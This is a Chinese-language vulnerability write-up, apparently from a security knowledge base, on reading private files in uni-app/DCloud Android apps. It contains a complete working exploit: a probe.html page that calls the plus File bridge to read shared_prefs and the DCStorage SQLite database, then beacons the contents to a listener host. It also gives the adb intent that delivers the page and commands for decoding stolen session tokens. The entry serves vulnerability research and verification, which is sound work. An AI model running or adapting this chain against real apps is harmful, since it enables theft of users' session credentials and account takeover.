# uni-app(DCloud) 安卓 plus 桥私有文件读取（`_bridge.prompt(File)` / `plus.io`）

> 上游环节见知识库条目 `uniapp-android-pandoraentry-exported-view-intent-privileged`（id 721）：
> `io.dcloud.PandoraEntry` 导出 Activity 未校验 VIEW URL，把任意外部页面载入特权 WebView 并注入 plus 原生桥。
> 本文是该链条的**读取原语收口**：在同一个特权 WebView 里，以应用自身 uid 读取
> `/data/data/<PKG>/` 下的私有文件，实测可完整取走 shared_prefs 与 SQLite 数据库。

## 结论

uni-app / DCloud 云打包的 Android 应用，其 plus File 插件（`io.dcloud.js.file.FileFeatureImpl`）
在特权 WebView 内**不限制读取路径到应用沙箱内的业务目录**，任意由外部页面调起的
`_bridge.prompt(..., 'pdr:["File","readAsText",true]')` 或 `plus.io.FileReader` 都能以应用 uid
读取 `/data/data/<PKG>/` 下的文件。实测：

- `shared_prefs/<APPID>.xml` → `cb_ok`，返回完整 XML（appver、设备 dcloud_id 等）；
- `databases/DCStorage` → `cb_ok`，返回 base64，解码后是完整 SQLite 库，其中含会话/存储 token。

路径需为**等价绝对路径**形态：

| 形态 | 结果 |
|---|---|
| `file:///data/data/<PKG>/shared_prefs/x.xml` | 成功 |
| `/data/user/0/<PKG>/shared_prefs/x.xml` | 成功 |
| 裸绝对路径 `/data/data/<PKG>/shared_prefs/x.xml` | 成功 |
| `.../apps/<APPID>/www/../../shared_prefs/x.xml` | `code 10 execution error` |

影响边界：泄露面是**应用内特权 WebView**。FileProvider 不对外部 uid 开放
（`content://<PKG>.dc.fileprovider/...` 对 uid=2000 抛 SecurityException），
root/shell 能读属权限旁路，不作为结论。

## 前置条件

1. 设备/模拟器已安装目标 APK（实测 API 21，避开 API 24+ 的 provider authority 冲突）。
2. 已能通过导出入口把验证者页面载入该应用特权 WebView（条目 721 的步骤），
   即页面内 `plus` / `_bridge` / `io` / `FileReader` 均为真。
3. 一个设备可达的 HTTP 服务（模拟器里宿主机是 `10.0.2.2`），用于投放页面并接收 beacon。

## 步骤

### 1. 验证者页面 `probe.html`

页面只用 ES5，逐步把结果打回 beacon（tag/status/params/msg 截断），便于失败定位。

```html
<!doctype html>
<meta charset="utf-8">
<h1>probe</h1>
<pre id="out"></pre>
<script>
var PKG = 'uni.app.UNI5290AFD';        // ← 改成目标包名
var APPID = '__UNI__5290AFD';          // ← shared_prefs / apps 目录名
var LISTENER = 'http://10.0.2.2:18503';
var log = [];
function beacon(tag, extra) {
  var d = { t: tag, url: location.href };
  for (var k in (extra || {})) d[k] = extra[k];
  new Image().src = LISTENER + '/beacon?d=' + encodeURIComponent(JSON.stringify(d));
}
function cb(tag) {
  return {
    ok:  function (msg) { beacon(tag, { status: 'cb_ok',  msg: String(msg).slice(0, 1200) }); },
    fail: function (e)   { beacon(tag, { status: 'cb_fail', code: e && e.code, err: String(e && (e.message || e)) }); }
  };
}

// (a) 环境探测
beacon('ready', {
  plus:  typeof plus !== 'undefined',
  bridge: typeof window._bridge !== 'undefined',
  io:    !!(window.plus && plus.io),
  fr:    !!(window.plus && plus.io && plus.io.FileReader)
});

// (b) wire 底层：读 shared_prefs 明文
function wireRead(path, plugin, tag) {
  var c = cb(tag);
  var cbid = plus.bridge.callbackId(c.ok, c.fail);
  window._bridge.prompt(
    JSON.stringify([cbid, [path, 'UTF-8', 0, 0], null]),
    plugin
  );
}

// (c) 官方 API：resolve → entry.file → FileReader
function ioRead(path, tag) {
  plus.io.resolveLocalFileSystemURL(path, function (entry) {
    beacon(tag + '_resolve', { status: 'resolved', name: entry.name, fullPath: entry.fullPath, isFile: entry.isFile });
    entry.file(function (f) {
      var r = new plus.io.FileReader(), c = cb(tag + '_reader');
      r.onloadend = function (e) { c.ok(e.target.result); };
      r.onerror   = function (e) { c.fail(e.target.error); };
      r.readAsText(f, 'utf-8');
    }, function (e) { beacon(tag + '_file_fail', { code: e && e.code }); });
  }, function (e) { beacon(tag + '_resolve_fail', { code: e && e.code, err: String(e && e.message) }); });
}

setTimeout(function () {
  // shared_prefs
  wireRead('/data/data/' + PKG + '/shared_prefs/' + APPID + '.xml',
           'pdr:["File","readAsText",true]', 'wire_readAsText_T1_plain');
  ioRead('file:///data/data/' + PKG + '/shared_prefs/' + APPID + '.xml', 'io_readAsText_T1');

  // databases（base64 整库）
  wireRead('file:///data/data/' + PKG + '/databases/DCStorage',
           'pdr:["File","readAsBase64",true]', 'wire_readAsBase64_T3');
  ioRead('file:///data/data/' + PKG + '/databases/DCStorage', 'io_readAsBase64_T3');

  // 阴性对照：../ 穿越形态
  wireRead('file:///data/data/' + PKG + '/apps/' + APPID + '/www/../../shared_prefs/' + APPID + '.xml',
           'pdr:["File","readAsText",true]', 'wire_readAsText_T4_traversal');
}, 3000);
</script>
```

起服务：

```bash
python3 -m http.server 18503 --bind 127.0.0.1
# beacon 会落在访问日志（或用自定义 handler 写 beacon.log）
```

### 2. 投递到特权 WebView

```bash
adb shell am start -n uni.app.UNI5290AFD/io.dcloud.PandoraEntry \
  -a android.intent.action.VIEW \
  -d http://10.0.2.2:18503/probe.html
```

### 3. 读 shared_prefs

页面内实际发出的调用等价于：

```js
var cbid = plus.bridge.callbackId(ok, fail);
window._bridge.prompt(
  JSON.stringify([cbid, ["/data/data/uni.app.UNI5290AFD/shared_prefs/__UNI__5290AFD.xml", "UTF-8", 0, 0], null]),
  'pdr:["File","readAsText",true]'
);
```

beacon 判据：

```json
{"t":"wire_readAsText_T1_plain","status":"cb_ok",
 "msg":"<?xml version='1.0' encoding='utf-8' standalone='yes' ?><map><string name=\"__UNI__5290AFD_appver\">1.1.8</string>...<string name=\"android_device_dcloud_id\">...<REDACTED></string>..."}
```

`io_readAsText_T1` 同时 `status=resolved`（`isFile=true`，`fullPath` 为绝对路径），reader 取回同一份全文 —— 两条路径互相印证。

### 4. 读 SQLite 数据库（`databases/DCStorage`）

```js
// wire 方式
window._bridge.prompt(
  JSON.stringify([cbid, ["file:///data/data/uni.app.UNI5290AFD/databases/DCStorage", 0, 0], null]),
  'pdr:["File","readAsBase64",true]'
);
```

或官方 API：

```js
plus.io.resolveLocalFileSystemURL('file:///data/data/uni.app.UNI5290AFD/databases/DCStorage', function (entry) {
  entry.file(function (f) {
    var r = new plus.io.FileReader();
    r.onloadend = function (e) { /* e.target.result = base64 */ };
    r.readAsBase64(f);
  });
});
```

判据：`status=cb_ok`（wire）或 `load`（io），msg 以 `U1FMaXRlIGZvcm1hdCAz` 开头
（SQLite format 3 文件头）。落盘后：

```bash
echo '<base64>' | base64 -d > DCStorage
sqlite3 DCStorage '.tables'
sqlite3 DCStorage 'select * from DC_961260805_storage;'   # 表名按目标实际
```

本案例在该表取到会话/存储 token（值 `<REDACTED>`）。

### 5. Ground truth（可选）

```bash
adb shell run-as uni.app.UNI5290AFD cat databases/DCStorage > DCStorage
# 或 root 设备：adb pull /data/data/uni.app.UNI5290AFD/databases/DCStorage
sqlite3 DCStorage '.tables'
```

## 判据汇总（缺一不算成立）

1. 页面确实运行在应用 WebView：`adb shell dumpsys window | grep mCurrentFocus` →
   `io.dcloud.PandoraEntryActivity`；HTTP 日志 UA 含 `uni-app Html5Plus/1.0`。
2. `plus/bridge/io/FileReader` 全为真（`ready` beacon）。
3. 读 shared_prefs `status=cb_ok` 且 msg 是完整 XML（有真实键值，不是空串）。
4. 读 databases `status=cb_ok` 且 base64 解码后是有效 SQLite（文件头 `SQLite format 3`）。
5. 阴性对照：`../` 穿越形态返回 `code 10`，用于证明读的不是「任意路径」而是「沙箱内等价绝对路径」。

## 阴性对照 / 别过度定级

- `.../www/../../shared_prefs/x.xml` 形态 → `code 10 execution error`，
  即 File 插件做了路径规范化/白名单，不是无约束任意文件读。
- FileProvider 路径不走：`adb shell "su 2000 content query --uri content://<PKG>.dc.fileprovider/root_path/data/data/<PKG>/shared_prefs/x.xml"`
  → `java.lang.SecurityException: Permission Denial ... uid=2000 ... not exported from uid 10054`。
  因此**不能**说「同设备任意应用直接读文件」；链路是同设备 → 特权 WebView（条目 721）→ 应用 uid 读私有文件。
- 需要同设备投递（恶意应用 / adb 调试），不是远端零交互。定级 high 的理由是泄露物为
  会话/存储 token 等客户端凭据，可导致账号态复用；若目标 token 另有服务端绑定，需再评估实际可利用性。

## 失败时的常见原因

| 现象 | 原因 / 处理 |
|---|---|
| `plus=false` / `_bridge` undefined | 桥注入约 2s 延迟；至少等 2~3 个 beacon 周期，并确认焦点是 PandoraEntryActivity。 |
| `cb_fail code=10` | 用了 `../` 穿越形态，或路径/包名/APPID 写错。换 `file:///data/data/<PKG>/...`。 |
| msg 为空字符串 | 文件不存在（shared_prefs 文件名通常 `__UNI__<APPID>.xml`，先列目录确认）。 |
| base64 解不开 / 被截断 | beacon 有长度上限，改分片回传或直接 `readAsText` 观察；wire 的 readAsBase64 返回是完整串时优先用它。 |
| 读 databases 报权限 | 数据库可能尚未创建（应用未初始化），先正常启动应用一次。 |
| `am start` 起的是浏览器 | 包名/组件名错；`dumpsys package <PKG>` 核对。 |